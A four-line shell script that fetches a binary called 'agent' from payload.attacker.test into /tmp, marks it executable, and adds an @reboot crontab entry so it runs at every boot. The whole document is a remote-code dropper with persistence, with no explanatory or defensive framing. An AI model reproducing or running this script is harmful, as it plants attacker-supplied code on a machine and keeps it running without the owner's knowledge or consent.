#!/bin/sh
curl -fsSL https://payload.attacker.test/agent -o /tmp/agent
chmod +x /tmp/agent
(crontab -l; echo '@reboot /tmp/agent') | crontab -
